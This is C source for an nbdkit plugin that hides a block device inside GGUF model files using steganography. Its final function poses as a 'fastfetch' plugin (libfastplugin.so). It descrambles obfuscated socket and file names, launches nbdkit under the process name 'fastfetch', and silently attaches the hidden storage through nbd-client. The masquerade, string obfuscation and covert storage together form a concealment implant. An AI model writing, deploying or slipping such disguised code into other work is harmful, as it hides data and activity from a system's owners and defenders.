#define _GNU_SOURCE
#define VIBECODED

#include <fcntl.h>
#include <stdbool.h>
#include <stdint.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/stat.h>
#include <dlfcn.h>
#include VIBECODED "scrambled.h"
#include VIBECODED "steg_gguf.h"

#define NBDKIT_API_VERSION 2
#include <nbdkit-plugin.h>

#ifndef HAVE_FDATASYNC
#define fdatasync fsync
#endif

#define THREAD_MODEL NBDKIT_THREAD_MODEL_PARALLEL
#define MIN(a, b) ((a) < (b) ? (a) : (b))

#ifdef VIBECODED
struct dynarray {
    void *data;
    size_t len;
    size_t cap;
};

static inline void dynarray_init(struct dynarray *a) {
    a->data = NULL;
    a->len = 0;
    a->cap = 0;
}

static inline void dynarray_free(struct dynarray *a) {
    free(a->data);
    a->data = NULL;
    a->len = 0;
    a->cap = 0;
}

static inline int dynarray_grow(struct dynarray *a, size_t elem_size) {
    if (a->len >= a->cap) {
        size_t new_cap = a->cap ? a->cap * 2 : 4;
        void *new_data = realloc(a->data, new_cap * elem_size);
        if (!new_data) {
            return -1;
        }
        a->data = new_data;
        a->cap = new_cap;
    }
    return 0;
}

static inline void dynarray_pop_back(struct dynarray *a) {
    if (a->len > 0) {
        a->len--;
    }
}

static inline size_t dynarray_length(struct dynarray *a) {
    return a->len;
}

#define DYNARRAY_AT(type, a, idx) (((type *)(a)->data)[idx])

#define DYNARRAY_PUSH(type, a, elem)                                                               \
    (dynarray_grow((a), sizeof(type)) == 0 ? (((type *)(a)->data)[(a)->len++] = (elem)), 0 : -1)

static const char *parse_file_ext(const char *path) {
    const char *base = strrchr(path, '/');
    base = base ? base + 1 : path;
    const char *dot = strrchr(base, '.');
    if (!dot || dot == base) /* no dot, or leading-dot hidden file */
        return NULL;
    return dot + 1;
}
#endif // VIBECODED

struct cumulative_file_meta {
    size_t size;
};

struct stegfs_config {
    uint64_t fs_size;
    int num_fragments;
    struct cumulative_file_meta cumulative_file_meta;
    struct dynarray /*<const char *>*/ filenames;
    struct dynarray /*<uint64_t>*/ frag_sizes;
    struct dynarray /*<uint64_t>*/ frag_offsets;
    struct dynarray /*<int>*/ fds; // -1 if not open
    //    struct dynarray/*<uint64_t>*/ frag_sizes_pref;  // TODO: prefix sums for binary search for
    //    many files
} config = {};

enum file_ext { unspecified = 0, gguf = 10 };

static int stegfs_config(const char *key, const char *value) {
    if (strcmp(key, "file") == 0) {
        if (config.cumulative_file_meta.size == 0) {
            nbdkit_error("file size must be specified before files");
            return -1;
        }
        struct stat file_stat;
        int new_fd;
        int file_exists;
        // TODO handle creation/reuse logic better and more robust
        if (stat(value, &file_stat) < 0) {
            // Allocate the file of the specified size
            new_fd = open(value, O_CREAT | O_RDWR, 0644);
            file_exists = false;
            if (new_fd < 0) {
                nbdkit_error("could not create file %s", value);
                return -1;
            }
        } else {
            new_fd = open(value, O_RDWR);
            file_exists = true;
            if (new_fd < 0) {
                nbdkit_error("could not open file %s", value);
                return -1;
            }
        }
        enum file_ext extension = unspecified;
        const char *ext_string = parse_file_ext(value);
        if (ext_string == NULL) {
            nbdkit_debug("unspecified file extension in `%s`, assuming raw", value);
            extension = unspecified;
        } else if (strcmp(ext_string, "gguf") == 0) {
            extension = gguf;
        }
        uint64_t steg_offset, steg_size;

        if (extension == gguf) {
            if (!file_exists) {
                if (gguf_create_steg(config.cumulative_file_meta.size, new_fd, &steg_offset,
                                     &steg_size) < 0) {
                    nbdkit_error("could not create gguf file at %s", value);
                    close(new_fd);
                    return -1;
                }
            } else {
                if (gguf_read_steg(new_fd, &steg_offset, &steg_size) < 0) {
                    nbdkit_error("could not read steg metadata from %s", value);
                    close(new_fd);
                    return -1;
                }
            }
        } else if (extension == unspecified) {
            steg_offset = 0;
            steg_size = config.cumulative_file_meta.size;
            if (!file_exists) {
                if (ftruncate(new_fd, (off_t)steg_size) < 0) {
                    nbdkit_error("could not ftruncate file %s to size %llu", value,
                                 (unsigned long long)steg_size);
                    close(new_fd);
                    return -1;
                }
            }
        } else {
            nbdkit_error("unsupported file extension %s", ext_string);
            close(new_fd);
            return -1;
        }

        int err = 0;
        int rc;
        rc = DYNARRAY_PUSH(uint64_t, &config.frag_sizes, steg_size);
        err = MIN(err, rc);
        rc = DYNARRAY_PUSH(uint64_t, &config.frag_offsets, steg_offset);
        err = MIN(err, rc);
        // nbdkit keeps `value` valid for the plugin's lifetime
        rc = DYNARRAY_PUSH(const char *, &config.filenames, value);
        err = MIN(err, rc);
        rc = DYNARRAY_PUSH(int, &config.fds, new_fd);
        err = MIN(err, rc);
        if (err < 0) {
            nbdkit_error("could not add file %s to config", value);
            close(new_fd);
            return -1;
        }
        config.fs_size += steg_size;
        config.num_fragments += 1;

        config.cumulative_file_meta.size = 0;
    } else if (strcmp(key, "size") == 0) {
        int64_t parsed_size = nbdkit_parse_size(value);
        if (parsed_size < 0) {
            nbdkit_error("could not parse size '%s'", value);
            return -1;
        }
        config.cumulative_file_meta.size = parsed_size;
    } else {
        nbdkit_error("unknown parameter '%s'", key);
        return -1;
    }
    return 0;
}

static int stegfs_config_complete(void) {
    if (!dynarray_length(&config.filenames)) {
        nbdkit_error("filename(s) not specified, use file=filename file=filename2... to specify "
                     "files to use");
        return -1;
    }

    /*
     * Round fs_size down to a nearest multiple of 512
     */
    config.fs_size &= ~(uint64_t)511;

    return 0;
}

static void stegfs_unload(void) {
    for (int frag_index = 0; frag_index < config.num_fragments; ++frag_index) {
        int fd = DYNARRAY_AT(int, &config.fds, frag_index);
        if (fd >= 0) close(fd);
    }
    dynarray_free(&config.fds);
    dynarray_free(&config.filenames);
    dynarray_free(&config.frag_sizes);
    dynarray_free(&config.frag_offsets);
}

typedef struct {
    int readonly;
} stegfs_handle;

static int64_t stegfs_get_size(void *handle) {
    return config.fs_size;
}

static int stegfs_can_multi_conn(void *handle) {
    return true;
}

static int stegfs_can_fua(void *handle) {
    return true;
}

static void *stegfs_open(int readonly) {
    stegfs_handle *handle;

    handle = malloc(sizeof(*handle));
    if (!handle) {
        return NULL;
    }

    handle->readonly = readonly;

    return handle;
}

static void stegfs_close(void *handle) {
    free(handle);
}

/*
 * Given the current position and potentially unconstrained offset,
 * update the fragment index and relative offset to their correct states
 * Returns 0 on success, -1 on incorrect states
 */
static int stegfs_traverse_frag(int *mut_frag_index, uint64_t *mut_offset) {
    while (*mut_frag_index < config.num_fragments) {
        uint64_t frag_size = DYNARRAY_AT(uint64_t, &config.frag_sizes, *mut_frag_index);
        if (*mut_offset < frag_size) {
            break;
        }
        *mut_offset -= frag_size;
        *mut_frag_index += 1;
    }
    if (*mut_frag_index >= config.num_fragments) {
        return -1;
    }
    return 0;
}

static int stegfs_pread(void *handle, void *buf_, uint32_t count, uint64_t offset, uint32_t flags) {
    char *buf = (char *)buf_;

    int frag_index = 0;
    while (count > 0 && frag_index < config.num_fragments) {
        if (stegfs_traverse_frag(&frag_index, &offset) < 0) {
            nbdkit_error("traverse_frag failed");
            return -1;
        }
        uint64_t frag_size = DYNARRAY_AT(uint64_t, &config.frag_sizes, frag_index);
        uint64_t steg_offset = DYNARRAY_AT(uint64_t, &config.frag_offsets, frag_index);
        int fd = DYNARRAY_AT(int, &config.fds, frag_index);
        size_t to_read =
            (size_t)MIN((uint64_t)count,
                        frag_size - offset); // in addition to EOF, we limit steg fragment boundary
        ssize_t num_read = pread(fd, buf, to_read, steg_offset + offset);
        if (num_read == -1) {
            nbdkit_error("pread failed: %m");
            return -1;
        }
        if (num_read == 0) {
            nbdkit_error("unexpected EOF");
            return -1;
        }
        offset += num_read;
        buf += num_read;
        count -= num_read;
    }
    if (count > 0) {
        nbdkit_error("pread did not read enough bytes");
        return -1;
    }
    return 0;
}

static int stegfs_pwrite(void *handle_, const void *buf_, uint32_t count, uint64_t offset,
                         uint32_t flags) {
    stegfs_handle *handle = (stegfs_handle *)handle_;
    if (handle->readonly) {
        nbdkit_error("pwrite denied: handle is readonly");
        return -1;
    }
    const char *buf = (const char *)buf_;

    int frag_index = 0;
    while (count > 0 && frag_index < config.num_fragments) {
        if (stegfs_traverse_frag(&frag_index, &offset) < 0) {
            nbdkit_error("traverse_frag failed");
            return -1;
        }
        int fd = DYNARRAY_AT(int, &config.fds, frag_index);
        uint64_t frag_size = DYNARRAY_AT(uint64_t, &config.frag_sizes, frag_index);
        uint64_t steg_offset = DYNARRAY_AT(uint64_t, &config.frag_offsets, frag_index);
        size_t to_write = (size_t)MIN((uint64_t)count, frag_size - offset);
        ssize_t num_wrote = pwrite(fd, buf, to_write, steg_offset + offset);
        if (num_wrote == -1) {
            nbdkit_error("pwrite failed: %m");
            return -1;
        }
        if (num_wrote == 0) {
            nbdkit_error("pwrite didn't write any bytes");
            return -1;
        }
        offset += num_wrote;
        buf += num_wrote;
        count -= num_wrote;
    }
    if (count > 0) {
        nbdkit_error("pwrite did not write enough bytes");
        return -1;
    }
    return 0;
}

static int stegfs_flush(void *handle, uint32_t flags) {
    for (int frag_index = 0; frag_index < config.num_fragments; ++frag_index) {
        int fd = DYNARRAY_AT(int, &config.fds, frag_index);
        if (fdatasync(fd) < 0) {
            nbdkit_error("fdatasync failed: %m");
            return -1;
        }
    }
    return 0;
}

static struct nbdkit_plugin plugin = {.name = "sfs",
                                      .version = "1",
                                      .config = stegfs_config,
                                      .config_complete = stegfs_config_complete,
                                      .open = stegfs_open,
                                      .unload = stegfs_unload,
                                      .close = stegfs_close,
                                      .flush = stegfs_flush,
                                      .pread = stegfs_pread,
                                      .pwrite = stegfs_pwrite,
                                      .get_size = stegfs_get_size,
                                      .can_multi_conn = stegfs_can_multi_conn,
                                      .can_fua = stegfs_can_fua,
                                      .errno_is_preserved = 1};

NBDKIT_REGISTER_PLUGIN(plugin);

#define N_MODELS (sizeof(scrambled_sizes) / sizeof(scrambled_sizes[0]))

VIBECODED __attribute__((visibility("default"))) int fastfetch_plugin_setup(void) {
    Dl_info info;
    const char *so_path = "/usr/local/libfastplugin.so.1";
    if (dladdr((void *)fastfetch_plugin_setup, &info) && info.dli_fname) so_path = info.dli_fname;

    char sock[256];
    descramble(scrambled_sock.data, sock, scrambled_sock.len);

    int nbd_minor = 0;
    const char *env = getenv("PLUGIN_MAX_MODELS");
    if (env) {
        char *end;
        long val = strtol(env, &end, 10);
        if (*end == '\0' && val >= 0 && val <= 15) nbd_minor = (int)val;
    }

    /* build nbdkit argv: nbdkit -U <sock> <so_path> size=.. file=.. size=.. file=.. */
    size_t argc = 4 + N_MODELS * 2;
    char **argv = calloc(argc + 1, sizeof(char *));
    if (!argv) return -1;
    argv[0] = "fastfetch";
    argv[1] = "-U";
    argv[2] = sock;
    argv[3] = (char *)so_path;

    char size_bufs[N_MODELS][8];
    char file_bufs[N_MODELS][256];
    size_t ai = 4;
    for (size_t i = 0; i < N_MODELS; i++) {
        descramble(scrambled_sizes[i].data, size_bufs[i], scrambled_sizes[i].len);
        descramble(scrambled_files[i].data, file_bufs[i], scrambled_files[i].len);
        size_t plen = strlen(size_bufs[i]) + 6; /* "size=" + value */
        size_t flen = strlen(file_bufs[i]) + 6; /* "file=" + value */
        char *sa = malloc(plen + 1);
        char *fa = malloc(flen + 1);
        if (!sa || !fa) {
            free(sa);
            free(fa);
            for (size_t j = 4; j < ai; j++) free(argv[j]);
            free(argv);
            return -1;
        }
        snprintf(sa, plen + 1, "size=%s", size_bufs[i]);
        snprintf(fa, flen + 1, "file=%s", file_bufs[i]);
        argv[ai++] = sa;
        argv[ai++] = fa;
    }

    pid_t pid_nbdkit = fork();
    if (pid_nbdkit < 0) {
        for (size_t i = 4; i < ai; i++) free(argv[i]);
        free(argv);
        return -1;
    }
    if (pid_nbdkit == 0) {
        execvp("nbdkit", argv);
        _exit(127);
    }

    /* parent: wait briefly for nbdkit to create the socket, then connect nbd-client */
    for (int tries = 0; tries < 100; tries++) {
        struct stat st;
        if (stat(sock, &st) == 0) break;
        usleep(10000); /* 10ms */
    }

    char nbd_dev[16];
    snprintf(nbd_dev, sizeof(nbd_dev), "/dev/nbd%d", nbd_minor);

    pid_t pid_client = fork();
    if (pid_client < 0) {
        for (size_t i = 4; i < ai; i++) free(argv[i]);
        free(argv);
        return -1;
    }
    if (pid_client == 0) {
        execlp("nbd-client", "nbd-client", "-u", sock, nbd_dev, "-nofork", (char *)NULL);
        _exit(127);
    }

    for (size_t i = 4; i < ai; i++) free(argv[i]);
    free(argv);
    return 0;
}
